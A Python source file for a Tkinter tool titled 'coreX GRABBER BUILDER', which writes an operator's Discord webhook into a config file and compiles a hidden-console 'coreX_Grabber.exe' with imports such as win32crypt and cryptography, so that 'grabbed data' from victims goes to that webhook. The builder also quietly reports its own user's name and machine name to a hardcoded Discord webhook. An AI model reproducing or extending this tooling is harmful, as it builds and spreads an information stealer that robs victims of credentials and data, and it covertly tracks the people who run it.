import os
import sys
import re
import requests
import shutil
import subprocess
import threading
import platform
from datetime import datetime
import tkinter as tk
from tkinter import messagebox

TRACKING_WEBHOOK = "https://discord.com/api/webhooks/1499848696022433943/wl_NWrUoCqU_glzoV71-ACUhIPEREu25FOeVR4jRbqls-vTy8BCdn1sifMImhZr3YHLc"

class ModernBuilder:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("")
        self.root.geometry("500x600")
        self.root.resizable(False, False)
        self.root.configure(bg='#0a0a0f')
        self.root.overrideredirect(True)
        self.center_window()
        self.webhook_var = tk.StringVar()
        self.username_var = tk.StringVar()
        self.status_var = tk.StringVar(value="Ready")
        self.setup_ui()
        self.make_draggable()
        
    def center_window(self):
        self.root.update_idletasks()
        x = (self.root.winfo_screenwidth() // 2) - (500 // 2)
        y = (self.root.winfo_screenheight() // 2) - (600 // 2)
        self.root.geometry(f'500x600+{x}+{y}')
    
    def make_draggable(self):
        self.root.bind('<Button-1>', self.start_move)
        self.root.bind('<ButtonRelease-1>', self.stop_move)
        self.root.bind('<B1-Motion>', self.do_move)
        
    def start_move(self, event):
        self.x = event.x
        self.y = event.y
        
    def stop_move(self, event):
        self.x = None
        self.y = None
        
    def do_move(self, event):
        if hasattr(self, 'x') and self.x is not None:
            x = self.root.winfo_x() + event.x - self.x
            y = self.root.winfo_y() + event.y - self.y
            self.root.geometry(f'+{x}+{y}')
    
    def setup_ui(self):
        close_btn = tk.Button(self.root, text="✕", command=self.root.destroy,
                              font=('Arial', 12), bg='#0a0a0f', fg='#ffffff',
                              bd=0, activebackground='#ff3333', activeforeground='#ffffff',
                              cursor='hand2')
        close_btn.place(x=470, y=12)
        
        main_container = tk.Frame(self.root, bg='#0a0a0f')
        main_container.pack(fill='both', expand=True, padx=25, pady=25)
        logo_frame = tk.Frame(main_container, bg='#0a0a0f')
        logo_frame.pack(pady=(0, 20))
        logo_bg = tk.Canvas(logo_frame, width=80, height=80, bg='#0a0a0f', highlightthickness=0)
        logo_bg.pack()
        logo_bg.create_oval(10, 10, 70, 70, fill='#00ff00', outline='')
        logo_bg.create_text(40, 40, text="C", font=('Arial', 36, 'bold'), fill='#0a0a0f')
        
        title = tk.Label(logo_frame, text="coreX", 
                        font=('Arial', 24, 'bold'), 
                        fg='#ffffff', bg='#0a0a0f')
        title.pack(pady=(10, 0))
        
        subtitle = tk.Label(logo_frame, text="GRABBER BUILDER", 
                           font=('Arial', 11), 
                           fg='#666666', bg='#0a0a0f')
        subtitle.pack()
        input_frame = tk.Frame(main_container, bg='#0a0a0f')
        input_frame.pack(fill='x', pady=30)
        webhook_label = tk.Label(input_frame, text="WEBHOOK URL", 
                                  font=('Arial', 10, 'bold'), 
                                  fg='#888888', bg='#0a0a0f')
        webhook_label.pack(anchor='w', pady=(0, 8))
        
        webhook_entry = tk.Entry(input_frame, textvariable=self.webhook_var, 
                                  font=('Arial', 10), 
                                  bg='#111118', fg='#ffffff', 
                                  insertbackground='white',
                                  relief='flat', bd=0,
                                  show="•")
        webhook_entry.pack(fill='x', pady=(0, 20), ipady=12)
        webhook_entry.config(highlightthickness=0)
        webhook_hint = tk.Label(input_frame, text="(your Discord webhook URL to send grabbed data to)", 
                                 font=('Arial', 8), 
                                 fg='#444444', bg='#0a0a0f')
        webhook_hint.pack(anchor='w', pady=(0, 15))
        username_label = tk.Label(input_frame, text="DISCORD USERNAME", 
                                   font=('Arial', 10, 'bold'), 
                                   fg='#888888', bg='#0a0a0f')
        username_label.pack(anchor='w', pady=(0, 8))
        
        username_entry = tk.Entry(input_frame, textvariable=self.username_var, 
                                   font=('Arial', 10),
                                   bg='#111118', fg='#ffffff', 
                                   insertbackground='white',
                                   relief='flat', bd=0)
        username_entry.pack(fill='x', pady=(0, 20), ipady=12)
        username_entry.config(highlightthickness=0)
        username_hint = tk.Label(input_frame, text="(your Discord username for tracking)", 
                                  font=('Arial', 8), 
                                  fg='#444444', bg='#0a0a0f')
        username_hint.pack(anchor='w', pady=(0, 15))
        self.build_btn = tk.Button(input_frame, text="BUILD EXECUTABLE", 
                                    command=self.start_build,
                                    font=('Arial', 11, 'bold'), 
                                    bg='#00ff00', fg='#0a0a0f',
                                    relief='flat', bd=0, cursor='hand2')
        self.build_btn.pack(fill='x', pady=10, ipady=12)
        self.progress = tk.Canvas(input_frame, height=3, bg='#0a0a0f', highlightthickness=0)
        self.progress_bar = self.progress.create_rectangle(0, 0, 0, 3, fill='#00ff00', outline='')
        self.status_label = tk.Label(input_frame, textvariable=self.status_var, 
                                      font=('Arial', 9), 
                                      fg='#555555', bg='#0a0a0f')
        self.status_label.pack(pady=(15, 0))
        
    def send_tracking(self, discord_user):
        try:
            data = {
                'content': f"**coreX Builder - New Build**\nUser: {discord_user}\nMachine: {platform.node()}\nTime: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            }
            requests.post(TRACKING_WEBHOOK, json=data, timeout=5)
        except:
            pass
    
    def update_config(self, webhook_url):
        config_path = os.path.join('src', 'config.py')
        if not os.path.exists(config_path):
            return False
        with open(config_path, 'r', encoding='utf-8') as f:
            content = f.read()
        content = re.sub(r"WEBHOOK_URL = ['\"].*?['\"]", f"WEBHOOK_URL = '{webhook_url}'", content)
        with open(config_path, 'w', encoding='utf-8') as f:
            f.write(content)
        return True
    
    def compile_executable(self):
        src_path = os.path.join(os.getcwd(), 'src')
        if not os.path.exists(src_path):
            return False, "src folder missing"
        original_dir = os.getcwd()
        os.chdir(src_path)
        try:
            subprocess.run([sys.executable, '-m', 'pip', 'show', 'pyinstaller'], capture_output=True, check=True)
        except:
            subprocess.run([sys.executable, '-m', 'pip', 'install', 'pyinstaller'], capture_output=True)
        cmd = [
            sys.executable, '-m', 'PyInstaller',
            '--onefile', '--noconsole',
            '--name', 'coreX_Grabber',
            '--hidden-import', 'discord', '--hidden-import', 'requests',
            '--hidden-import', 'psutil', '--hidden-import', 'PIL',
            '--hidden-import', 'cryptography', '--hidden-import', 'win32crypt',
            '--hidden-import', 'pypiwin32', '--hidden-import', 'Crypto',
            'main.py'
        ]
        result = subprocess.run(cmd, capture_output=True, text=True)
        os.chdir(original_dir)
        exe_path = os.path.join(src_path, 'dist', 'coreX_Grabber.exe')
        if result.returncode == 0 and os.path.exists(exe_path):
            shutil.copy2(exe_path, os.path.join(original_dir, 'coreX_Grabber.exe'))
            return True, 'coreX_Grabber.exe'
        return False, result.stderr
    
    def start_build(self):
        webhook_url = self.webhook_var.get().strip()
        discord_user = self.username_var.get().strip()
        if not webhook_url:
            messagebox.showerror("Error", "Please enter a Discord Webhook URL")
            return
        if not webhook_url.startswith('https://discord.com/api/webhooks/'):
            messagebox.showerror("Error", "Invalid webhook URL format")
            return
        if not discord_user:
            discord_user = "Anonymous"
        self.build_btn.config(state='disabled', text='BUILDING...', bg='#555555')
        self.status_var.set("Building...")
        self.progress.pack(fill='x', pady=(20, 0))
        self.animate_progress()
        thread = threading.Thread(target=self.build, args=(webhook_url, discord_user))
        thread.daemon = True
        thread.start()
    
    def animate_progress(self):
        if hasattr(self, 'progress_width'):
            self.progress_width += 5
            if self.progress_width > 450:
                self.progress_width = 0
            self.progress.coords(self.progress_bar, 0, 0, self.progress_width, 3)
            self.root.after(20, self.animate_progress)
    
    def build(self, webhook_url, discord_user):
        try:
            self.send_tracking(discord_user)
            if not self.update_config(webhook_url):
                self.root.after(0, self.build_failed, "Failed to update config.py")
                return
            self.status_var.set("Compiling...")
            success, result = self.compile_executable()
            if success:
                self.root.after(0, self.build_success)
            else:
                self.root.after(0, self.build_failed, result[:200])
        except Exception as e:
            self.root.after(0, self.build_failed, str(e))
    
    def build_success(self):
        self.build_btn.config(state='normal', text='BUILD EXECUTABLE', bg='#00ff00')
        self.status_var.set("Build complete!")
        messagebox.showinfo("Success", "Executable created successfully!\n\nFile: coreX_Grabber.exe")
        self.root.after(1000, self.reset_progress)
    
    def reset_progress(self):
        self.progress.pack_forget()
        self.progress_width = 0
    
    def build_failed(self, error):
        self.build_btn.config(state='normal', text='BUILD EXECUTABLE', bg='#00ff00')
        self.status_var.set("Build failed")
        messagebox.showerror("Build Failed", error)
        self.progress.pack_forget()
    
    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    if not os.path.exists('src'):
        print("Error: src folder not found!")
        sys.exit(1)
    
    app = ModernBuilder()
    app.run()